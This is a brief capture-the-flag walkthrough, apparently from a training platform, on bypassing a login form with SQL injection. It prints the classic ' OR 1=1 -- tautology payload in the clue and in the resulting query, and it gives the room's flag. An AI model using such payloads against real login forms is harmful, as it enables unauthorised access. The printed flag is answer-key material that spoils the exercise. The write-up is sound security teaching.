# Let Myself In
## Brief
If the Bandits' files are there for the taking, she's going in after them the exact same way they did. No key. No password. Time to sneak past the front door.

### Goals
- Bypass a login using a basic SQL injection payload

### Clues Provided
```
SELECT * FROM users WHERE username = '' OR 1=1 -- ' AND password = '';
```
## Walkthrough
We launch the site and are presented with our a login.
[./images/First Login.png]
The site includes an SQL preview panel which we can utilize to create an SQL injection.

The preview outputs the following:

[Query Pane  example](../images/query-pane.png)



```
SELECT * FROM users WHERE username = 'username1' AND password = 'password123';
```

```
SELECT * FROM users WHERE username = ''' OR 1=1 --' AND password = '''';
```

Flag: THM{SN34K3D_P45T_TH3_FR0NT_D00R}
## Lessons Learned